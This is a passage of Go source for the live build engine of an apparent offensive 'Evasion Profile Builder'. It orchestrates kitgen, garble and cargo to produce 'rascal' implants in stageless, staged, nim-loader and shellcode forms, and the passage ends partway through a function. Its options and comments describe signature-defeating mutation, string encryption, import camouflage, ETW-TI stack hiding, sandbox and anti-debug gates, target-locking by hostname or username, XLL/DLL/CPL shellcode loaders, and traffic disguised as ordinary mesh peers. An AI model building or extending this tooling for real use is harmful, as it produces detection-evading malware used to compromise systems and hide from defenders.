package main

// Live payload build engine for the Evasion Profile Builder ("Execute" button).
//
// The Evasion Builder web UI (static/evasion.gohtml, served at /evasion) already
// produces a validated evasion profile + a copy-paste `kitgen generate …` command
// string. This engine turns that command into a REAL build the operator can run
// from the browser, streaming the pipeline stages + build log back over SSE
// (see buildapi.go). It intentionally does NOT import kitgen (the builder is
// `package main`); like controller/bluecheck.go's rebuildVariant it drives a
// kitgen binary — but with StdoutPipe streaming instead of a buffered
// CombinedOutput, so the operator watches each stage live.
//
// Four parametrizable strategies (operator-selected in the UI):
//   host-kitgen      resolve a kitgen binary (build ./kitgen/ from source if none
//                    is on PATH), then `kitgen generate` — fully self-contained
//                    (kitgen carries its own embedded Go toolchain).
//   raw-host         a plain host `go build` / `garble build` of ./rascal (or
//                    ./cmd/stub for staged), baking key + profile via -ldflags.
//                    No kitgen permutation/junk-code (honest skip); --mutate IS
//                    applied, in-process, because it is a pure Go byte-edit
//                    (pkg/mutate) rather than a kitgen-only capability.
//   docker           a containerized raw-host build (build/Dockerfile.kitgen gives
//                    a pinned go + garble + zig); needs a docker daemon.
//   release-download download a prebuilt kitgen for the host platform from the
//                    GitHub Release, verify it against checksums.txt, then run it
//                    like host-kitgen. Needs network — an OPSEC deanon risk.
//
// OPSEC (warnings, not refusals): the operator signing PRIVATE key is NEVER put on
// kitgen's argv and NEVER written to the streamed log. When the request supplies no
// public key we generate an Ed25519 keypair in-process, pass only the PUBLIC half
// via --key, and hand the private half back to the operator's own loopback browser
// as a discrete `keypair` event (mirrors kitgen printing it to the operator's
// terminal). A defensive redactor also masks any stray "Private Key" line. The
// staged-mode PSK is read from the controller's own $MESH_PSK env and passed to the
// child via cmd.Env — never argv, never logged.

import (
	"bufio"
	"context"
	"crypto/ed25519"
	"crypto/rand"
	"crypto/sha256"
	"encoding/base64"
	"encoding/hex"
	"fmt"
	"io"
	"net/http"
	"os"
	"os/exec"
	"path/filepath"
	"regexp"
	"runtime"
	"slices"
	"strconv"
	"strings"
	"time"

	"internal/sync-mesh/pkg/buildreq"
	"internal/sync-mesh/pkg/canary"
	"internal/sync-mesh/pkg/loaderpack"
	"internal/sync-mesh/pkg/mutate"
	"internal/sync-mesh/pkg/scanengine"
)

// goHostOSArch returns the controller host's GOOS/GOARCH (the platform a
// downloaded release kitgen must match).
func goHostOSArch() (string, string) { return runtime.GOOS, runtime.GOARCH }

// --- release-download coordinates -------------------------------------------
// The GitHub Release publishing side already exists (.github/workflows/release.yml
// builds kitgen-<os>-<arch> for every platform + a checksums.txt via goreleaser).
// These are the consuming coordinates; the version tracks kitgen's own const.
const (
	releaseRepo    = "BenjiTrapp/raccoons-den"
	releaseVersion = "v1.1.0" // matches kitgen/main.go `const version`
	dockerImageTag = "rd-kitgen-builder"
)

// buildStage keys — the canonical ordered pipeline the UI renders. The server
// emits {stage:<key>, state:running|done|failed}; the client derives planned/
// skipped states itself from the config and marks priors done as later stages run.
const (
	stageKitgen    = "kitgen"    // resolve/build/download the builder
	stageToolchain = "toolchain" // kitgen: extract embedded Go toolchain
	stageWorkspace = "workspace" // kitgen: extract source.tar.gz
	stagePermute   = "permute"   // kitgen: per-build permutation (+junk-code)
	stageCompile   = "compile"   // go build / garble
	stageCoreCfg   = "corecfg"   // rust: kitgen stamps the core config blob
	stageProfile   = "profile"   // the evasion profile; skipped on the rust path
	stageSCLoad    = "scload"    // shellcode: in-tree loader/sc wrap (XLL/DLL/CPL)
	stageNimWrap   = "nimwrap"   // nim-loader cross-compile (windows/amd64)
	stageMutate    = "mutate"    // pkg/mutate metadata clean
	stageAppBundle = "appbundle" // darwin .app wrap
	stagePackage   = "package"   // final artifact ready
)

// buildRequest is the decoded /api/evasion/build body.
type buildRequest struct {
	ProfileYAML []byte // resolved from the posted profile (written to a temp file)
	GOOS        string
	GOARCH      string
	Mode        string // stageless | staged | nim-loader | shellcode
	// Engagement is the engagement that was active when this build STARTED,
	// captured by handleBuildStart. It is not read from getActiveEngagement() at
	// the end: a Rust build takes about twenty minutes and runs detached, so the
	// operator can switch engagement inside that window, and a finish-time read
	// would file one client's implant hash in another client's tree.
	Engagement string
	// Language and RustTarget travel from buildStartRequest: the engine routes on
	// the language before it looks at the strategy, so a Rust request cannot fall
	// through to the Go path.
	Language   string
	RustTarget string
	// RustBuildID is minted ONCE per request by rustArtefactFor, which two
	// callers reach: the build and the naming. See that function on why the
	// cache is here.
	RustBuildID string
	// RustExec is the external-command runner this build uses, or nil for the
	// default. ON THE REQUEST and not in a package variable: see `runnerFor`.
	RustExec rustExecFunc
	Strategy string // host-kitgen | raw-host | docker | release-download
	PubKey   string // optional operator Ed25519 pubkey (base64); auto-gen if empty

	Garble bool
	// GarbleLiterals additionally passes -literals (string-literal encryption):
	// removes the residual x/sys Win32 API-name strings a capability profile cannot
	// drop, at ~2.6x the image size (measured). Opt-in.
	GarbleLiterals bool
	Mutate         bool
	// MutateGoal picks between the two mutation goals, which disagree per field:
	// "" or "fingerprint" defeats hash/signature matching (the historical
	// default), "conform" aims at header-anomaly hunting and static ML. Measured,
	// they are not interchangeable — see pkg/mutate/conformity.go.
	MutateGoal string
	// IATCamouflage sizes the benign imports --junk-code adds on Windows.
	IATCamouflage string
	JunkCode      bool

	// Capability profile (pkg/capset): CapSet is the posted profile name
	// (full|standard|minimal|sleeper|custom), CapTags the resolved negative
	// `nocap_*` build tags that actually remove the code, Caps the short allowlist
	// stamped into pkg/buildtag so the running implant can report what it can do.
	// All three empty == a full build, exactly as before.
	CapSet  string
	CapTags []string
	Caps    string

	// staged mode
	PayloadURL string
	KeyURL     string
	Argv0      string

	// nim-loader mode
	LoaderDisguise string

	// CanaryB64, when non-empty, is a base64-encoded canary.Config baked into the
	// stageless rascal (buildtag.CanaryTokensB64) — burn tripwires. Assembled by
	// buildapi.go from the posted canary form; decoy-token identity + self-check/
	// reaction config only (no secrets). Mirrors kitgen BuildConfig.CanaryB64.
	CanaryB64 string

	// shellcode mode (in-tree loader/sc wrap of BYO shellcode). ShellcodePath is a
	// temp file buildapi.go decoded from the posted base64 (never logged). Format ∈
	// dll|xll|cpl, Technique ∈ the loader/sc technique set. The Gate*/ProcName fields
	// thread the Evasion Builder's environmental-keying choices into loader/sc/gates.nim
	// as -d: flags (GateHostname/GateUsername/ProcName are target-lock values the loader
	// auto-obfuscates; never logged).
	Technique           string
	Format              string
	ShellcodePath       string
	GateTpm             bool
	GateDomainJoined    bool
	GateMinRamMb        int
	GateMinCpus         int
	GateAbortIfDebugged bool
	GateHostname        string
	GateUsername        string
	ProcName            string

	// ProxyLoad routes the pool_direct technique's RW->RX protection flip through
	// the clean-stack thread-pool jmp-trampoline (loader/sc/proxyload.nim, ETW-TI
	// stack hiding). ProxyCallback (optional, module!func) overrides the proxied
	// 4-arg protect thunk; default kernel32!VirtualProtect. Both are no-ops for a
	// non-pool_direct technique (build.sh warns). The fully parametrizable
	// arbitrary-call / NtProtect-NtAlloc proxy surface lives in bof-src/proxyload.
	ProxyLoad     bool
	ProxyCallback string

	// Transport selects the p2p transport the built rascal uses. Matches the
	// values kitgen --transport accepts: "", "tcp", "ws", "both", "ovl",
	// "ovl+tcp", "rly", "rly+tcp". Empty means the rascal default (tcp). An
	// overlay transport (ovl or ovl+tcp) automatically adds the meshalt build
	// tag and a relay one (rly or rly+tcp) the relayalt tag.
	// OvlPeers, OvlListen, OvlAllow carry the overlay peer lists to bake
	// (comma-separated URIs / key fingerprints), threaded via -ldflags -X or
	// --ovl-* kitgen flags.
	Transport string
	OvlPeers  string
	OvlListen string
	OvlAllow  string

	// The five relay settings, threaded the same way (--rly-* kitgen flags,
	// or -X stamps for the raw-host and docker strategies that never run
	// kitgen). Strings, including the duration, because that is what the
	// rascal's own flags parse and all a linker -X can write; RlyAnytime is a
	// bool here and is stamped only when true.
	//
	// EVERY RULE ABOUT THEM LIVES IN KITGEN, deliberately: the two enums, the
	// refusal of an idle window under a persistent posture, and the lint that
	// warns about a baked host all belong to one resolver, so the API can
	// reject nothing here and still not be the place a bad combination gets
	// through. The controller carries no relay code at all and must not — not
	// pkg/rlymesh, not pkg/node, not libp2p — because that would put the relay
	// API strings into a binary with no build tag to keep them out.
	RlyHost     string
	RlyLifetime string
	RlyIdle     string
	RlySignal   string
	RlyAnytime  bool
}

// buildEvent is one SSE frame. Type is one of: stage, log, keypair, done, error.
type buildEvent struct {
	Type   string `json:"type"`
	Stage  string `json:"stage,omitempty"`
	State  string `json:"state,omitempty"` // running | done | failed | skipped
	Line   string `json:"line,omitempty"`
	Detail string `json:"detail,omitempty"`

	// keypair (loopback only, never logged/audited)
	PubKey  string `json:"pubKey,omitempty"`
	PrivKey string `json:"privKey,omitempty"`

	// done
	Artifact string `json:"artifact,omitempty"` // base filename
	Path     string `json:"path,omitempty"`     // absolute path (operator-side)
	Size     int64  `json:"size,omitempty"`
	SHA256   string `json:"sha256,omitempty"`

	// scan (Type == "scan"): a pipeline checkpoint's own Detection-Challenge-
	// style score, captured at a point the final artifact will no longer be —
	// today, the compiled artifact right before pkg/mutate overwrites it in
	// place. Streamed to the requesting (loopback) browser like every other
	// field here and ALSO retained on the job (see buildJob.emit) so
	// handleBuildScan can compare it against the final artifact later without
	// a second build. See docs/OBFUSCATION_PIPELINE_BLUEPRINT.md.
	Scan    *scanengine.Result `json:"scan,omitempty"`
	Conform *conformAxis       `json:"conform,omitempty"`
}

var (
	ansiRE    = regexp.MustCompile(`\x1b\[[0-9;?]*[a-zA-Z]`)
	privKeyRE = regexp.MustCompile(`(?i)private key.*`)
	privB64RE = regexp.MustCompile(`[A-Za-z0-9+/]{80,}={0,2}`)
	compileRE = regexp.MustCompile(`compiling `)
)

// buildPathFor is the one place that decides WHICH engine builds a request.
//
// IT KEYS ON THE LANGUAGE ALONE, before the strategy, and that order is the
// whole point. `validateLanguage` refused `rust` for months with the reason
// "preflight would promise a Rust plan and the build would hand back a GO
// artefact"; the refusal was the only safe answer because nothing routed. With a
// Rust branch in place, the unsafe answer becomes reachable — a `default:` that
// falls through to the Go strategies — so the decision is lifted out of
// `runBuild` into a function a test can drive without building anything.
//
// Shellcode outranks the strategy, exactly as `runBuild` did before this
// existed.
func buildPathFor(req *buildRequest) string {
	if req.Language == "rust" {
		return "rust"
	}
	if req.Mode == modeShellcodeName {
		return "shellcode"
	}
	return req.Strategy
}

// rustCrateDir is the Rust core's crate directory as an absolute path, when the
// process is inside the tree.
//
// "ABSOLUTELY" WAS THE OLD WORD AND IT OVERSTATED THIS. `findRepoRoot` walks UP
// from the working directory, so the path it returns is absolute but the lookup
// still needs the CWD to be somewhere inside the checkout — run from `/` and
// there is no root to find. Review 2026-11-27, minor #16.
//
// MEASURED 2026-11-27: `cmd.Dir = "core-rs"` failed with
// `chdir core-rs: no such file or directory` the first time the engine ran from
// anywhere but the repository root. The demo starts the controller from the
// root, so it would never have shown this.
//
// `findRepoRoot` RATHER THAN A SECOND WALK: it is what the kitgen and raw-host
// strategies already use, and two ways to find one tree is two ways to find the
// wrong one.
func rustCrateDir() (string, error) {
	root, err := findRepoRoot()
	if err != nil {
		return "", fmt.Errorf("locating the repository root for the rust crate: %w", err)
	}
	return filepath.Join(root, "core-rs"), nil
}

// rustCargoBin is cargo's path, from $PATH or from where rustup puts it.
//
// MEASURED 2026-11-27: the first build through this engine failed with
// `exec: "cargo": executable file not found in $PATH` on a host where cargo
// works — rustup installs into ~/.cargo/bin, which a login shell adds to PATH
// and a service does not. scripts/full-live-demo.sh's rust_stage already
// carries this same fallback, so an engine that failed where the shell
// succeeded would be a difference with no reason behind it.
//
// THE ERROR NAMES BOTH PLACES IT LOOKED, because "not found in $PATH" sends an
// operator to fix a PATH when the file may simply not be installed.
func rustCargoBin() (string, error) {
	if p, err := exec.LookPath("cargo"); err == nil {
		return p, nil
	}
	home, herr := os.UserHomeDir()
	if herr != nil {
		return "", fmt.Errorf("cargo is not on $PATH and this user's home directory could not "+
			"be resolved, so rustup's own ~/.cargo/bin could not be tried: %w", herr)
	}
	candidate := filepath.Join(home, ".cargo", "bin", "cargo")
	if st, err := os.Stat(candidate); err == nil && !st.IsDir() {
		return candidate, nil
	}
	return "", fmt.Errorf("cargo was not found on $PATH nor at %s, where rustup installs it; "+
		"install the toolchain or add it to the controller's PATH", candidate)
}

// rustExec runs an external command for the Rust path, STREAMING its output.
//
// A VARIABLE so a test can judge the argv without a toolchain: the order of the
// two calls, and the shape of the flags handed to the second, are the things
// most worth pinning. A stamp that runs before the build stamps the previous
// artefact, and a `--key` that names no file fails after a full cargo run.
//
// `streamOnly` AND NOT CombinedOutput, which it used to use. This is the one
// screen that exists because builds used to be opaque: buffering meant
// `#build-log` stayed empty for the whole cargo run, the progress parser never
// fired, and a failure interpolated kitgen's twenty-line ANSI banner into one
// error string with no stripping. Every other engine path streams.
//
// AND THE CONTEXT IS HONOURED. `buildRegistry.sweep` cancels a job at its
// 30-minute TTL and removes the work directory; with `exec.Command` that killed
// nothing, so cargo and kitgen kept running and kept writing into a deleted
// directory, under a sweep whose own comment calls the path "leave-no-trace".
// rustExecDefault IS THE DEFAULT, not the switch. The runner a build uses lives
// on its `buildRequest` (`RustExec`), and this is what an unset one falls back
// to — see `runnerFor` and `swapRustExec`.
var rustExecDefault = func(ctx context.Context, req *buildRequest, emit func(buildEvent), name string, args ...string) error {
	bin := name
	stage := stageCompile
	if name == "cargo" {
		c, err := rustCargoBin()
		if err != nil {
			return err
		}
		bin = c
	}
	if name == "kitgen" {
		// THE STAMP IS ITS OWN STAGE, AND KITGEN IS NOT RESOLVED ALOUD TWICE.
		//
		// This read `stage = stageKitgen` and passed `emit` into the resolve, so
		// an operator watching the pipeline saw `kitgen` go done -> running ->
		// done AFTER compile had already finished: a completed step appearing to
		// restart, then a `skipped` on top of it.
		//
		// MEASURED 2026-12-04 off the raw SSE stream of a live build, where the
		// detail field told them apart: `kitgen/running <- resolving kitgen`
		// arrived twice, the second time after `compile/done`, because
		// `runRustCore` already resolves kitgen up front (and reports it) before
		// cargo runs.
		//
		// WHAT THIS REMOVES IS THE BACKWARDS MOVE, not the duplicates, and the
		// duplicates were miscounted twice before being measured.
		//
		// MEASURED on a live build 2026-12-04, darwin/arm64, kitgen on PATH —
		// the whole stage stream was:
		//
		//	kitgen/running   resolving kitgen
		//	kitgen/done      (no detail)      <- the engine's own advance
		//	kitgen/done      kitgen resolved  <- the explicit close below
		//	compile/running  cargo: <triple>
		//	compile/done     (no detail)
		//	compile/done     cargo: <triple>
		//	corecfg/running  corecfg append
		//	corecfg/done     (no detail)
		//	corecfg/done     corecfg append
		//	profile/skipped  the evasion profile is NOT baked …
		//
		// So THREE duplicate consecutive pairs remain, one per stage this path
		// uses, and they all have the same cause: the engine advances priors with
		// a no-detail `done` as a later stage starts, and each step also emits
		// its own `done` carrying the detail. They are harmless — `setStage` is
		// idempotent and the second says more than the first.
		//
		// An earlier draft of this comment offered the duplicate count as the
		// evidence for all three causes; a second said "two on PATH, three from
		// source". Both were reasoned rather than counted, and both were wrong.
		//
		// Those are harmless: `setStage` is idempotent and the second carries the
		// detail the first lacks. The one removed here was a stage moving
		// BACKWARDS, which is not. An earlier draft of this comment claimed the
		// measurement as evidence for all three duplicates, and a later one got
		// the remaining count wrong by a host; both were corrected by review.
		//
		// AND THE DUPLICATE SHAPE IS ENGINE-WIDE, not a Rust defect: `runDocker`
		// and the Go host-kitgen path close `kitgen` through `streamOnly` and
		// then emit their own `done` in exactly the same way.
		//
		// The resolve is kept because it yields the path, and it is cheap on the
		// second call; only its REPORTING is silenced, since the caller already
		// reported the same work.
		stage = stageCoreCfg
		// ONLY THE STAGE EVENTS ARE DROPPED. A bare `func(buildEvent) {}` here
		// silenced everything, so if this call ever had to fall through to
		// `go build ./kitgen/` the "building from source" notice, the whole
		// streamed build output and the failure all vanished, leaving the
		// wrapped error as the only trace.
		b, err := resolveOrBuildKitgen(ctx, func(e buildEvent) {
			if e.Type != "stage" {
				emit(e)
			}
		})
		if err != nil {
			return fmt.Errorf("resolving kitgen for the rust stamp: %w", err)
		}
		bin = b
	}
	cmd := exec.CommandContext(ctx, bin, args...)
	if name == "cargo" {
		dir, derr := rustCrateDir()
		if derr != nil {
			return derr
		}
		cmd.Dir = dir
	}
	return streamOnly(cmd, req, emit, stage)
}

// rustExecFunc is the runner's shape, named so a request can carry one.
type rustExecFunc func(context.Context, *buildRequest, func(buildEvent), string, ...string) error

// runnerFor is the runner this build uses: its own, or the default.
//
// THE RUNNER IS PER-REQUEST SINCE 2026-12-09, which is the reviewer's own shape
// for F-I6. It was a package variable, and `swapRustExec` wrote it while a live
// goroutine read it: `handleBuildStart` hands the work to `safego.GoOnce` and
// returns, so a test's `defer restore()` could fire while the build was still
// running — a genuine data race, and worse, the restored default then ran REAL
// cargo from a test. The test was fixed on 2026-12-08 to wait for the job (F-I6),
// and this removes the sharp edge instead of asking every future test to
// remember it.
func runnerFor(req *buildRequest) rustExecFunc {
	if req != nil && req.RustExec != nil {
		return req.RustExec
	}
	return rustExecDefault
}

// swapRustExec replaces the DEFAULT runner and returns the restore.
//
// KEPT FOR THE TESTS THAT DRIVE A PATH WHICH BUILDS ITS OWN REQUEST — the
// handler ones, where there is no `buildRequest` to attach a runner to before
// the POST. A test that already has the request should set `req.RustExec`
// instead and share nothing.
func swapRustExec(f rustExecFunc) func() {
	prev := rustExecDefault
	rustExecDefault = f
	return func() { rustExecDefault = prev }
}

// rustIdentify is the identify string a Rust core is stamped with.
//
// THE VALUE rust_stage HAS USED against a real mesh since 2026-11-23, and it
// must not name the language: a probe configured with
// "internal/sync-mesh@v0.5.2-rust" joined a mesh perfectly and announced the
// word to every peer on it, measured 2026-11-19. The identify field's whole
// purpose is to look like everything else.
const rustIdentify = "internal/sync-mesh@v0.5.2-0.20261119080355-fd593a369a42"

// checkIdentify refuses an identify string that names the language.
//
// A FUNCTION, SO THE RULE CAN FAIL. This check used to sit inside
// `rustCoreStamp` comparing a `const` assigned two lines above it — a tautology
// that could not fail for any input, in the one place the measurement above is
// the whole point. "A guard that cannot fail is worse than no guard" is this
// branch's own standard, and the day identify becomes configurable is the day
// the rule has to still be there.
func checkIdentify(identify string) error {
	if strings.Contains(strings.ToLower(identify), "rust") {
		return fmt.Errorf("the identify string %q names the language; a probe measured "+
			"2026-11-19 announcing exactly that to every peer on the mesh, which is the "+
			"anomaly-by-contrast this field exists to prevent", identify)
	}
	return nil
}

// rustArtefact is EVERYTHING a Rust request implies, decided in one place.
//
// ONE RULE AND NOT FOUR GUARDS, which a review on 2026-11-27 asked for after
// finding the four drifting apart: the delivery mode was unchecked (so a
// `shellcode` request silently discarded the operator's bytes and built a core),
// the profile was inherited from the Go capset (so the default stamped
// `Profile: full` on a core carrying Tier A only, and every refusal then read
// "deploy a wider profile" than full), the artefact was named from GOOS/GOARCH
// (so an aarch64 ELF was written as `rascal-linux-amd64`), and the target was
// never checked against the table that holds its requirements.
//
// WHAT A RUST ARTEFACT IS:
//
//   - mode `stageless`, and nothing else. `rustNeeds` blocks the rest with a
//     reason, so accepting one here would be the engine keeping a plan the
//     preflight refused.
//   - profile `sleeper`. MEASURED in pkg/capset: `sleeper` is `{}` — nothing
//     beyond core — while `minimal` is `{bof}`, and this core has no BOF loader.
//     `sleeper` is the only profile name whose meaning matches `caps=core`.
//   - caps `core`, never wider: a core stamped wider advertises capability
//     groups it answers with a refusal.
//   - a name from the TRIPLE, because that is what the bytes are.
type rustArtefact struct {
	Triple   string
	Profile  string
	Caps     string
	BuildID  string
	Identify string
	Name     string
}

func rustArtefactFor(req *buildRequest) (rustArtefact, error) {
	var a rustArtefact

	triple := strings.TrimSpace(req.RustTarget)
	if triple == "" {
		return a, fmt.Errorf("a rust build needs a target triple (rust_target); " +
			"pkg/buildreq/rust.go names the ones this tree knows")
	}
	if !buildreq.KnownRustTarget(triple) {
		return a, fmt.Errorf("%q is not a rust target this tree knows; the requirements are "+
			"per-target and there is no row for it, so a build would have no verdict behind "+
			"it. Known: %s", triple, strings.Join(buildreq.RustTargetTriples(), ", "))
	}

	if m := strings.TrimSpace(req.Mode); m != "" && m != modeStagelessName {
		return a, fmt.Errorf("a rust core is built stageless and %q was asked for; the Rust "+
			"path builds a core only, which is what the preflight already reports for every "+
			"other mode. Leave the delivery on stageless.", m)
	}

	if c := strings.TrimSpace(req.Caps); c != "" && c != "core" {
		return a, fmt.Errorf("a rust core is stamped caps=core and nothing wider; %q would "+
			"advertise capability groups this core answers with a refusal, so an operator "+
			"would route work to a peer that cannot do it", c)
	}

	// THE CAPSET IS A GO CONCEPT and the Rust core has one honest answer for it.
	// `full` and the empty default are MAPPED, because an operator leaving the
	// Go default alone has not asked for anything; a capset that NAMES groups is
	// refused, because they asked for something this core cannot carry.
	//
	// WHAT THE REFUSAL IS ACTUALLY ABOUT, corrected (review F-M3). It used to
	// say a named profile "would advertise capability groups this core answers
	// with a refusal", and that is not what the profile name does: the
	// advertisement is `caps`, which the check above pins to `core` whatever
	// the profile says. `scripts/full-live-demo.sh` stamps
	// `--profile minimal --caps core` by hand and the core starts, joins and
	// answers — so reachability was never the objection.
	//
	// The objection is that the PROFILE NAME IS WHAT AN OPERATOR READS: it is
	// the `Profile:` line in `info` and the `profile=` field in every
	// capability refusal. Go's `minimal` means core+bof, so a Rust core
	// stamped `minimal` tells its operator it has a BOF loader in the same
	// breath as refusing `bof-list` for want of one. `sleeper` is the profile
	// whose name means what this core is.
	switch strings.TrimSpace(req.CapSet) {
	case "", "full", "sleeper":
		a.Profile = "sleeper"
	default:
		return a, fmt.Errorf("the capability profile %q is a name an operator reads back from "+
			"this core — in `info`'s Profile line and in every capability refusal's "+
			"`profile=` field — and it would claim capability groups this core does not "+
			"carry: it is Tier A plus `info` and `tunnel`, with no BOF loader. Leave the "+
			"profile at its default or pick sleeper, which is the one that means what this "+
			"core is.", req.CapSet)
	}

	// MINTED ONCE PER REQUEST, not once per call. This function is called from
	// TWO places — `runRustCore`, which builds, and `artifactName`, which only
	// wants the name — so every build minted two ids and threw one away
	// (review F-M4). The discarded one is harmless today because the NAME does
	// not carry the id, and that is precisely why it would not stay harmless:
	// the day the name or a log line embeds it, the two callers disagree about
	// what this build is called, and the stamped core carries a third answer
	// from whichever call happened to be the build's.
	//
	// THE REQUEST IS THE CACHE because it is what both callers share and it
	// lives exactly as long as the build does.
	if req.RustBuildID == "" {
		id, berr := canary.MintBuildID()
		if berr != nil {
			return a, fmt.Errorf("minting a build id for the rust core: %w", berr)
		}
		req.RustBuildID = id
	}

	a.Triple = triple
	a.Caps = "core"
	a.BuildID = req.RustBuildID
	a.Identify = rustIdentify
	if err := checkIdentify(a.Identify); err != nil {
		return a, err
	}
	// NAMED FROM THE TRIPLE, not from GOOS/GOARCH: the UI hardcodes
	// `goarch: 'amd64'` and defaults goos to linux, so a default build wrote an
	// aarch64 ELF as `rascal-linux-amd64`. "The bytes look like what they asked
	// for" is this gate's own failure mode; here the NAME lied about the bytes,
	// which an operator acts on before running `file`.
	a.Name = "core-rs-" + triple
	if strings.Contains(triple, "windows") {
		a.Name += ".exe"
	}
	return a, nil
}

// runRustCore builds the Rust core for req.RustTarget and stamps it.
//
// THE SEQUENCE IS THREE STEPS, NOT TWO, and the comment here used to say two
// while citing `scripts/full-live-demo.sh`'s rust_stage as proof. rust_stage
// writes the operator key to a FILE first:
//
//	printf '%s' "$OPA_PUB" > "${work}/op.pub"          # :1493
//	cargo build --release --target <triple>
//	kitgen corecfg append --key "${work}/op.pub" …     # :1496
//
// The engine dropped the middle one and passed the base64 key straight to
// `--key`. kitgen's two `--key` flags have OPPOSITE meanings — `generate --key
// <base64>` and `corecfg append --key <FILE>` — so every build from the selector
// failed after a full cargo release build with "the operator public key file
// does not exist (path not quoted, in case it is a secret)": a message about a
// key file for a key the operator never supplied. Found by a review on
// 2026-11-27; the citation was real and the code did not reproduce it.
//
// `core-rs` AS THE WORKING DIRECTORY, not `--manifest-path` from the root:
// core-rs/.cargo/config.toml is only read when the crate is the CWD, and a
// build from the root silently fails to link musl.
func runRustCore(ctx context.Context, req *buildRequest, pub, outPath string, emit func(buildEvent)) error {
	art, aerr := rustArtefactFor(req)
	if aerr != nil {
		return aerr
	}

	// BOTH TOOLS ARE RESOLVED BEFORE EITHER RUNS, and that order is the fix.
	//
	// `rustExec` resolved kitgen LAZILY, on the kitgen invocation — i.e. after
	// `cargo build --release` had already finished. `resolveOrBuildKitgen` falls
	// back to `go build ./kitgen/`, which fails on a tree that has never run
	// `make kitgen` (its own error says so: it needs assets/source.tar.gz and a
	// toolchain). So an operator on such a host waited out a full cargo release
	// build and THEN got `build kitgen: …`.
	//
	// THAT IS THE SAME FAILURE SHAPE AS THE CRITICAL THIS BRANCH ALREADY PAID
	// FOR — "every build from the selector failed AFTER a full cargo release
	// build", that time because `--key` was handed base64 where kitgen reads a
	// file. Found by review 2026-11-30, for a different missing piece, on a host
	// the preflight called workable: `pkg/buildreq/rust.go` listed only cargo.
	//
	// Cargo is resolved by `rustCargoBin` inside `rustExec`, which is cheap and
	// fails immediately; kitgen is the one that can take minutes and can
	// compile. Asking for it first costs nothing when it is present and saves
	// the whole cargo run when it is not.
	// AND THE STAGE IS CLOSED, which the first version of this fix broke.
	//
	// `rustExec` used to set `stage = stageKitgen`, so `streamOnly` closed the
	// kitgen stage with a `done` when the stamp ran. Moving the stamp to its own
	// stage removed the only terminal event kitgen got on this path — and ONLY
	// ON A HEALTHY HOST: when kitgen is NOT on PATH, `resolveOrBuildKitgen`
	// builds it through `streamOnly(…, stageKitgen)` and the `done` arrives.
	// With kitgen on PATH it returns after a log line and nothing closes it, so
	// step one of the pipeline spun forever on a SUCCESSFUL build.
	//
	// That is the same lie with worse polarity than the one the fix set out to
	// remove: a step that restarts looks odd, a permanent spinner reads as hung.
	// Found by an adversarial review of this fix, which proved it by putting a
	// stub kitgen on PATH. 2026-12-04.
	if _, kerr := resolveOrBuildKitgen(ctx, emit); kerr != nil {
		emit(buildEvent{Type: "stage", Stage: stageKitgen, State: "failed", Detail: kerr.Error()})
		return fmt.Errorf("resolving kitgen before the rust build: %w", kerr)
	}
	emit(buildEvent{Type: "stage", Stage: stageKitgen, State: "done", Detail: "kitgen resolved"})
	if _, cerr := rustCargoBin(); cerr != nil {
		// THE RUST ARM MARKED NOTHING FAILED. `runBuild`'s release-download and
		// host-kitgen arms both do; `case "rust"` returned the error straight
		// out and `buildapi.go` emits a bare `{type:"error"}` with no stage, so
		// a build that died here left kitgen and compile mid-flight with
		// nothing marked failed — on the two failures this file's own comments
		// call the common ones.
		emit(buildEvent{Type: "stage", Stage: stageCompile, State: "failed", Detail: cerr.Error()})
		return cerr
	}

	// THE KEY GOES IN A FILE, as rust_stage does and as `profPath` already does
	// a few lines above in runBuild. 0600 and inside the job's own directory,
	// which the registry sweeps.
	keyPath := filepath.Join(filepath.Dir(outPath), "op.pub")
	if err := os.WriteFile(keyPath, []byte(strings.TrimSpace(pub)), 0o600); err != nil {
		return fmt.Errorf("writing the operator key for the rust stamp: %w", err)
	}

	emit(buildEvent{Type: "stage", Stage: stageCompile, State: "running", Detail: "cargo: " + art.Triple})
	run := runnerFor(req)
	if err := run(ctx, req, emit, "cargo", "build", "--release", "--target", art.Triple); err != nil {
		return fmt.Errorf("cargo build for %s: %w", art.Triple, err)
	}
	emit(buildEvent{Type: "stage", Stage: stageCompile, State: "done", Detail: "cargo: " + art.Triple})

	crate, cerr := rustCrateDir()
	if cerr != nil {
		return cerr
	}
	// THE BURN TRIPWIRES, WHICH WERE DROPPED BY OMISSION RATHER THAN NECESSITY.
	//
	// `buildapi.go` assembles `req.CanaryB64` from the posted canary spec, the
	// Go path bakes it through ldflags, and `kitgen corecfg append` has
	// `--canary-tokens` while `core-rs`'s own `corecfg::Config` carries
	// `canary_tokens_b64`. The Rust branch passed neither. So an operator
	// configured three tripwires on the Builder and got an artefact with none —
	// not because there was no route, but because nobody connected the one that
	// already existed on both sides. Found by review 2026-11-30.
	//
	// A FILE, NOT AN ARGUMENT, and that is measured rather than assumed:
	// `--canary-tokens` takes a path (kitgen/corecfg.go), exactly as `--key`
	// does — and handing `--key` base64 instead of a file was the Critical that
	// made every Rust build fail AFTER a full cargo run. 0600 and inside the
	// job's own directory, which the registry sweeps, like the key above.
	var canaryPath string
	if req.CanaryB64 != "" {
		canaryPath = filepath.Join(filepath.Dir(outPath), "canary.b64")
		if err := os.WriteFile(canaryPath, []byte(strings.TrimSpace(req.CanaryB64)), 0o600); err != nil {
			return fmt.Errorf("writing the canary tokens for the rust stamp: %w", err)
		}
	}

	plain := filepath.Join(crate, "target", art.Triple, "release", "core-rs")
	emit(buildEvent{Type: "stage", Stage: stageCoreCfg, State: "running", Detail: "corecfg append"})
	// THE ARGV AS A SLICE, so the optional tokens can be appended without a
	// second copy of the fixed part to keep in step.
	stampArgs := []string{
		"corecfg", "append",
		"--in", plain, "--out", outPath, "--key", keyPath,
		"--profile", art.Profile, "--caps", art.Caps,
		"--build-id", art.BuildID, "--identify", art.Identify,
	}
	if canaryPath != "" {
		stampArgs = append(stampArgs, "--canary-tokens", canaryPath)
	}
	// `--force` BECAUSE THE ENGINE OWNS outPath. kitgen refuses an existing
	// --out by default so a person running it by hand cannot silently configure
	// the wrong file — a protection that does not apply to a directory this
	// build created. MEASURED 2026-11-27 by running the append twice by hand:
	// without --force the second returns "the --out path already exists; pass
	// --force to replace it" and the first artefact stays. NOT measured by
	// building twice through the engine — that attempt reported two identical
	// build ids and the cause was Go's TEST CACHE silently skipping the second
	// run, not the missing flag. The instrument lied before the code did.
	stampArgs = append(stampArgs, "--force")
	if err := run(ctx, req, emit, "kitgen", stampArgs...); err != nil {
		return fmt.Errorf("stamping the rust core: %w", err)
	}
